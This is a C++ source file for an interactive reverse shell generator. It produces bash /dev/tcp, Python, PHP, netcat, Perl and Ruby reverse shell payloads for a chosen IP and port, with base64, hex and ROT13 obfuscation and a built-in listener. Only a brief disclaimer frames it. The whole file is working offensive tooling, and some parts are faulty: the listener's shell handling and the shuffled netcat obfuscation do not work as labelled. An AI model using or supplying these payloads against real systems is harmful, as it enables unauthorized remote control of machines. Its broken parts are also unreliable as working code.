#include <iostream>
#include <csignal>    // For SIGTERM
#include <sys/wait.h> // For waitpid()
#include <string>
#include <vector>
#include <map>
#include <random>
#include <random>
#include <algorithm>
#include <fstream>
#include <sstream>
#include <iomanip>
#include <cstdlib>
#include <cstring>
#include <arpa/inet.h>
#include <unistd.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <thread>
#include <atomic>
#include <openssl/evp.h>

using namespace std;

// ANSI Color Codes
#define RESET   "\033[0m"
#define RED     "\033[31m"
#define GREEN   "\033[32m"
#define YELLOW  "\033[33m"
#define BLUE    "\033[34m"
#define MAGENTA "\033[35m"
#define CYAN    "\033[36m"

class ReverseShellGenerator {
private:
    string ip;
    int port;
    
public:
    ReverseShellGenerator(const string& ip = "127.0.0.1", int port = 4444) 
        : ip(ip), port(port) {}
    
    void setTarget(const string& newIp, int newPort) {
        ip = newIp;
        port = newPort;
    }
    
    void printBanner() {
        cout << RED << R"(
  _____  ______ ______ _    _ _______ ______  _____  _    _ 
 |  __ \|  ____|  ____| |  | |__   __|  ____|/ ____|| |  | |
 | |__) | |__  | |__  | |  | |  | |  | |__  | (___  | |__| |
 |  _  /|  __| |  __| | |  | |  | |  |  __|  \___ \ |  __  |
 | | \ \| |____| |____| |__| |  | |  | |____ ____) || |  | |
 |_|  \_\______|______|\____/   |_|  |______|_____/ |_|  |_|
                                                            
)" << RESET << endl;
        cout << CYAN << "Reverse Shell Generator v2.0" << RESET << endl;
        cout << YELLOW << "Authorized Use Only!" << RESET << "\n\n";
    }
    
    // Obfuscation techniques
    string rot13(const string& input) {
        string output = input;
        for (char& c : output) {
            if (isalpha(c)) {
                char base = islower(c) ? 'a' : 'A';
                c = (c - base + 13) % 26 + base;
            }
        }
        return output;
    }
    
    string base64Encode(const string& input) {
        const string base64_chars = 
            "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
            "abcdefghijklmnopqrstuvwxyz"
            "0123456789+/";
        
        string ret;
        int i = 0;
        int j = 0;
        unsigned char char_array_3[3];
        unsigned char char_array_4[4];
        
        for (size_t n = 0; n < input.size(); n++) {
            char_array_3[i++] = input[n];
            if (i == 3) {
                char_array_4[0] = (char_array_3[0] & 0xfc) >> 2;
                char_array_4[1] = ((char_array_3[0] & 0x03) << 4) + ((char_array_3[1] & 0xf0) >> 4);
                char_array_4[2] = ((char_array_3[1] & 0x0f) << 2) + ((char_array_3[2] & 0xc0) >> 6);
                char_array_4[3] = char_array_3[2] & 0x3f;
                
                for(i = 0; i < 4; i++)
                    ret += base64_chars[char_array_4[i]];
                i = 0;
            }
        }
        
        if (i) {
            for(j = i; j < 3; j++)
                char_array_3[j] = '\0';
            
            char_array_4[0] = (char_array_3[0] & 0xfc) >> 2;
            char_array_4[1] = ((char_array_3[0] & 0x03) << 4) + ((char_array_3[1] & 0xf0) >> 4);
            char_array_4[2] = ((char_array_3[1] & 0x0f) << 2) + ((char_array_3[2] & 0xc0) >> 6);
            char_array_4[3] = char_array_3[2] & 0x3f;
            
            for (j = 0; j < i + 1; j++)
                ret += base64_chars[char_array_4[j]];
            
            while(i++ < 3)
                ret += '=';
        }
        
        return ret;
    }
    
    string hexEncode(const string& input) {
        stringstream ss;
        for (unsigned char c : input) {
            ss << "\\x" << hex << setw(2) << setfill('0') << (int)c;
        }
        return ss.str();
    }
    
    // Generate reverse shell payloads
    string generateBash(bool obfuscated = false) {
        string payload = "bash -i >& /dev/tcp/" + ip + "/" + to_string(port) + " 0>&1";
        
        if (obfuscated) {
            string encoded = base64Encode(payload);
            payload = "echo '" + encoded + "' | base64 -d | bash";
        }
        
        return payload;
    }
    
    string generatePython(bool obfuscated = false) {
        string payload = 
            "import socket,subprocess,os\n"
            "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)\n"
            "s.connect((\"" + ip + "\"," + to_string(port) + "))\n"
            "os.dup2(s.fileno(),0)\n"
            "os.dup2(s.fileno(),1)\n"
            "os.dup2(s.fileno(),2)\n"
            "p=subprocess.call([\"/bin/sh\",\"-i\"])";
        
        if (obfuscated) {
            payload = rot13(payload);
        }
        
        return payload;
    }
    
    string generatePHP(bool obfuscated = false) {
        string payload = 
            "$sock=fsockopen(\"" + ip + "\"," + to_string(port) + ");"
            "exec(\"/bin/sh -i <&3 >&3 2>&3\");";
        
        if (obfuscated) {
            payload = hexEncode(payload);
            payload = "eval(hex2bin('" + payload + "'));";
        }
        
        return "<?php " + payload + " ?>";
    }
    
    string generateNetcat(bool obfuscated = false) {
        string payload = "nc -e /bin/sh " + ip + " " + to_string(port);
        
        if (obfuscated) {
            vector<string> parts = {"/bin/sh", "-c", "'nc", "-e", "/bin/sh", ip, to_string(port) + "'"};
            std::random_device rd;
std::mt19937 g(rd());
std::shuffle(parts.begin(), parts.end(), g);           
            payload = "";
            for (const auto& part : parts) {
                payload += part + " ";
            }
        }
        
        return payload;
    }
    
    string generatePerl(bool obfuscated = false) {
        string payload = 
            "perl -e 'use Socket;"
            "$i=\"" + ip + "\";$p=" + to_string(port) + ";"
            "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
            "if(connect(S,sockaddr_in($p,inet_aton($i)))){"
            "open(STDIN,\">&S\");"
            "open(STDOUT,\">&S\");"
            "open(STDERR,\">&S\");"
            "exec(\"/bin/sh -i\");};'";
        
        return payload;
    }
    
    string generateRuby(bool obfuscated = false) {
        string payload = 
            "ruby -rsocket -e '"
            "exit if fork;"
            "c=TCPSocket.new(\"" + ip + "\",\"" + to_string(port) + "\");"
            "$stdin.reopen(c);"
            "$stdout.reopen(c);"
            "$stderr.reopen(c);"
            "exec(\"/bin/sh -i\")'";
        
        return payload;
    }
    
    // Generate encoded payloads
    string generateEncodedPayload(const string& language, const string& encoding) {
        string rawPayload;
        
        if (language == "bash") rawPayload = generateBash(false);
        else if (language == "python") rawPayload = generatePython(false);
        else if (language == "php") rawPayload = generatePHP(false);
        else return "Unsupported language";
        
        if (encoding == "base64") {
            return base64Encode(rawPayload);
        } else if (encoding == "hex") {
            return hexEncode(rawPayload);
        } else if (encoding == "rot13") {
            return rot13(rawPayload);
        }
        
        return "Unsupported encoding";
    }
    
    // Listener implementation
    void startListener() {
        cout << GREEN << "[*] Starting reverse shell listener on port " << port << RESET << endl;
        
        int server_fd, client_fd;
        struct sockaddr_in address;
        int opt = 1;
        int addrlen = sizeof(address);
        
        // Create socket
        if ((server_fd = socket(AF_INET, SOCK_STREAM, 0)) == 0) {
            perror("socket failed");
            return;
        }
        
        // Set socket options
        if (setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt))) {
            perror("setsockopt");
            return;
        }
        
        address.sin_family = AF_INET;
        address.sin_addr.s_addr = INADDR_ANY;
        address.sin_port = htons(port);
        
        // Bind socket
        if (bind(server_fd, (struct sockaddr *)&address, sizeof(address)) < 0) {
            perror("bind failed");
            return;
        }
        
        // Listen for connections
        if (listen(server_fd, 3) < 0) {
            perror("listen");
            return;
        }
        
        cout << YELLOW << "[*] Waiting for incoming connection..." << RESET << endl;
        
        // Accept connection
        if ((client_fd = accept(server_fd, (struct sockaddr *)&address, (socklen_t*)&addrlen)) < 0) {
            perror("accept");
            return;
        }
        
        cout << GREEN << "[+] Connection received!" << RESET << endl;
        
        // Handle shell
        handleShell(client_fd);
        
        close(client_fd);
        close(server_fd);
    }
    
    void handleShell(int client_fd) {
        char buffer[1024] = {0};
        
        // Send welcome message
        string welcome = "Reverse Shell Connection Established!\n";
        send(client_fd, welcome.c_str(), welcome.length(), 0);
        
        // Create pipes for I/O
        int stdin_pipe[2], stdout_pipe[2];
        pipe(stdin_pipe);
        pipe(stdout_pipe);
        
        pid_t pid = fork();
        
        if (pid == 0) {
            // Child process - shell
            close(stdin_pipe[1]);
            close(stdout_pipe[0]);
            
            dup2(stdin_pipe[0], STDIN_FILENO);
            dup2(stdout_pipe[1], STDOUT_FILENO);
            dup2(stdout_pipe[1], STDERR_FILENO);
            
            execl("/bin/sh", "sh", "-i", NULL);
            exit(0);
        } else {
            // Parent process - handle network
            close(stdin_pipe[0]);
            close(stdout_pipe[1]);
            
            fd_set readfds;
            int max_fd = max(client_fd, stdout_pipe[0]) + 1;
            
            cout << CYAN << "\n[*] Reverse shell session started. Type 'exit' to quit." << RESET << endl;
            cout << YELLOW << "shell> " << RESET;
            cout.flush();
            
            while (true) {
                FD_ZERO(&readfds);
                FD_SET(client_fd, &readfds);
                FD_SET(stdout_pipe[0], &readfds);
                
                int activity = select(max_fd, &readfds, NULL, NULL, NULL);
                
                if (activity < 0) {
                    perror("select");
                    break;
                }
                
                // Check for data from shell stdout
                if (FD_ISSET(stdout_pipe[0], &readfds)) {
                    char shell_buf[1024];
                    int bytes = read(stdout_pipe[0], shell_buf, sizeof(shell_buf));
                    if (bytes > 0) {
                        send(client_fd, shell_buf, bytes, 0);
                    }
                }
                
                // Check for data from network
                if (FD_ISSET(client_fd, &readfds)) {
                    int bytes = recv(client_fd, buffer, sizeof(buffer), 0);
                    if (bytes > 0) {
                        write(stdin_pipe[1], buffer, bytes);
                        
                        // Check for exit command
                        buffer[bytes] = '\0';
                        if (strstr(buffer, "exit") != NULL) {
                            cout << "\n[*] Exit command received. Closing connection." << endl;
                            break;
                        }
                    } else if (bytes == 0) {
                        cout << "\n[*] Client disconnected." << endl;
                        break;
                    }
                }
            }
            
            kill(pid, SIGTERM);
            waitpid(pid, NULL, 0);
        }
    }
    
    // Save payload to file
    void saveToFile(const string& filename, const string& content) {
        ofstream file(filename);
        if (file.is_open()) {
            file << content;
            file.close();
            cout << GREEN << "[+] Payload saved to " << filename << RESET << endl;
        } else {
            cout << RED << "[-] Failed to save file" << RESET << endl;
        }
    }
    
    // Display menu
    void displayMenu() {
        cout << "\n" << CYAN << "=== Reverse Shell Generator ===" << RESET << endl;
        cout << "1. Generate Bash Reverse Shell" << endl;
        cout << "2. Generate Python Reverse Shell" << endl;
        cout << "3. Generate PHP Reverse Shell" << endl;
        cout << "4. Generate Netcat Reverse Shell" << endl;
        cout << "5. Generate Perl Reverse Shell" << endl;
        cout << "6. Generate Ruby Reverse Shell" << endl;
        cout << "7. Generate Encoded Payload" << endl;
        cout << "8. Start Listener" << endl;
        cout << "9. Change IP/Port (Current: " << ip << ":" << port << ")" << endl;
        cout << "0. Exit" << endl;
        cout << "Choose option: ";
    }
    
    void run() {
        printBanner();
        
        while (true) {
            displayMenu();
            
            int choice;
            cin >> choice;
            cin.ignore();
            
            switch (choice) {
                case 1: {
                    cout << "\n" << YELLOW << "=== Bash Reverse Shell ===" << RESET << endl;
                    cout << "1. Normal payload" << endl;
                    cout << "2. Obfuscated payload" << endl;
                    cout << "Choice: ";
                    int subchoice;
                    cin >> subchoice;
                    
                    string payload = generateBash(subchoice == 2);
                    cout << "\n" << GREEN << "Payload:" << RESET << endl;
                    cout << payload << endl;
                    
                    cout << "\nSave to file? (y/n): ";
                    char save;
                    cin >> save;
                    if (save == 'y' || save == 'Y') {
                        saveToFile("bash_reverse.sh", payload);
                    }
                    break;
                }
                
                case 2: {
                    cout << "\n" << YELLOW << "=== Python Reverse Shell ===" << RESET << endl;
                    cout << "1. Normal payload" << endl;
                    cout << "2. Obfuscated (ROT13)" << endl;
                    cout << "Choice: ";
                    int subchoice;
                    cin >> subchoice;
                    
                    string payload = generatePython(subchoice == 2);
                    cout << "\n" << GREEN << "Payload:" << RESET << endl;
                    cout << payload << endl;
                    
                    cout << "\nSave to file? (y/n): ";
                    char save;
                    cin >> save;
                    if (save == 'y' || save == 'Y') {
                        saveToFile("python_reverse.py", payload);
                    }
                    break;
                }
                
                case 3: {
                    cout << "\n" << YELLOW << "=== PHP Reverse Shell ===" << RESET << endl;
                    cout << "1. Normal payload" << endl;
                    cout << "2. Obfuscated (Hex)" << endl;
                    cout << "Choice: ";
                    int subchoice;
                    cin >> subchoice;
                    
                    string payload = generatePHP(subchoice == 2);
                    cout << "\n" << GREEN << "Payload:" << RESET << endl;
                    cout << payload << endl;
                    
                    cout << "\nSave to file? (y/n): ";
                    char save;
                    cin >> save;
                    if (save == 'y' || save == 'Y') {
                        saveToFile("php_reverse.php", payload);
                    }
                    break;
                }
                
                case 4: {
                    string payload = generateNetcat();
                    cout << "\n" << YELLOW << "=== Netcat Reverse Shell ===" << RESET << endl;
                    cout << GREEN << "Payload:" << RESET << endl;
                    cout << payload << endl;
                    break;
                }
                
                case 5: {
                    string payload = generatePerl();
                    cout << "\n" << YELLOW << "=== Perl Reverse Shell ===" << RESET << endl;
                    cout << GREEN << "Payload:" << RESET << endl;
                    cout << payload << endl;
                    break;
                }
                
                case 6: {
                    string payload = generateRuby();
                    cout << "\n" << YELLOW << "=== Ruby Reverse Shell ===" << RESET << endl;
                    cout << GREEN << "Payload:" << RESET << endl;
                    cout << payload << endl;
                    break;
                }
                
                case 7: {
                    cout << "\n" << YELLOW << "=== Encoded Payload ===" << RESET << endl;
                    cout << "Select language (bash/python/php): ";
                    string lang;
                    cin >> lang;
                    
                    cout << "Select encoding (base64/hex/rot13): ";
                    string enc;
                    cin >> enc;
                    
                    string payload = generateEncodedPayload(lang, enc);
                    cout << "\n" << GREEN << "Encoded Payload:" << RESET << endl;
                    cout << payload << endl;
                    break;
                }
                
                case 8: {
                    cout << "\n" << YELLOW << "=== Starting Listener ===" << RESET << endl;
                    thread listenerThread(&ReverseShellGenerator::startListener, this);
                    listenerThread.detach();
                    cout << "Press Enter to return to menu...";
                    cin.ignore();
                    cin.get();
                    break;
                }
                
                case 9: {
                    cout << "\nEnter new IP: ";
                    string newIp;
                    cin >> newIp;
                    
                    cout << "Enter new port: ";
                    int newPort;
                    cin >> newPort;
                    
                    setTarget(newIp, newPort);
                    cout << GREEN << "[+] Target updated to " << newIp << ":" << newPort << RESET << endl;
                    break;
                }
                
                case 0: {
                    cout << "\n" << RED << "Exiting..." << RESET << endl;
                    return;
                }
                
                default:
                    cout << RED << "Invalid choice!" << RESET << endl;
            }
            
            cout << "\nPress Enter to continue...";
            cin.ignore();
            cin.get();
        }
    }
};

int main() {
    // Disclaimer
    cout << RED << "================================================" << RESET << endl;
    cout << YELLOW << "        DISCLAIMER: FOR EDUCATIONAL USE ONLY" << RESET << endl;
    cout << RED << "================================================" << RESET << endl;
    cout << "This tool is for authorized security testing only.\n";
    cout << "Use only on systems you own or have permission to test.\n";
    cout << "The developer is not responsible for misuse.\n";
    cout << RED << "================================================" << RESET << endl;
    
    cout << "\nDo you accept responsibility for proper use? (y/n): ";
    char accept;
    cin >> accept;
    
    if (accept != 'y' && accept != 'Y') {
        cout << "Exiting..." << endl;
        return 0;
    }
    
    ReverseShellGenerator generator;
    generator.run();
    
    return 0;
}
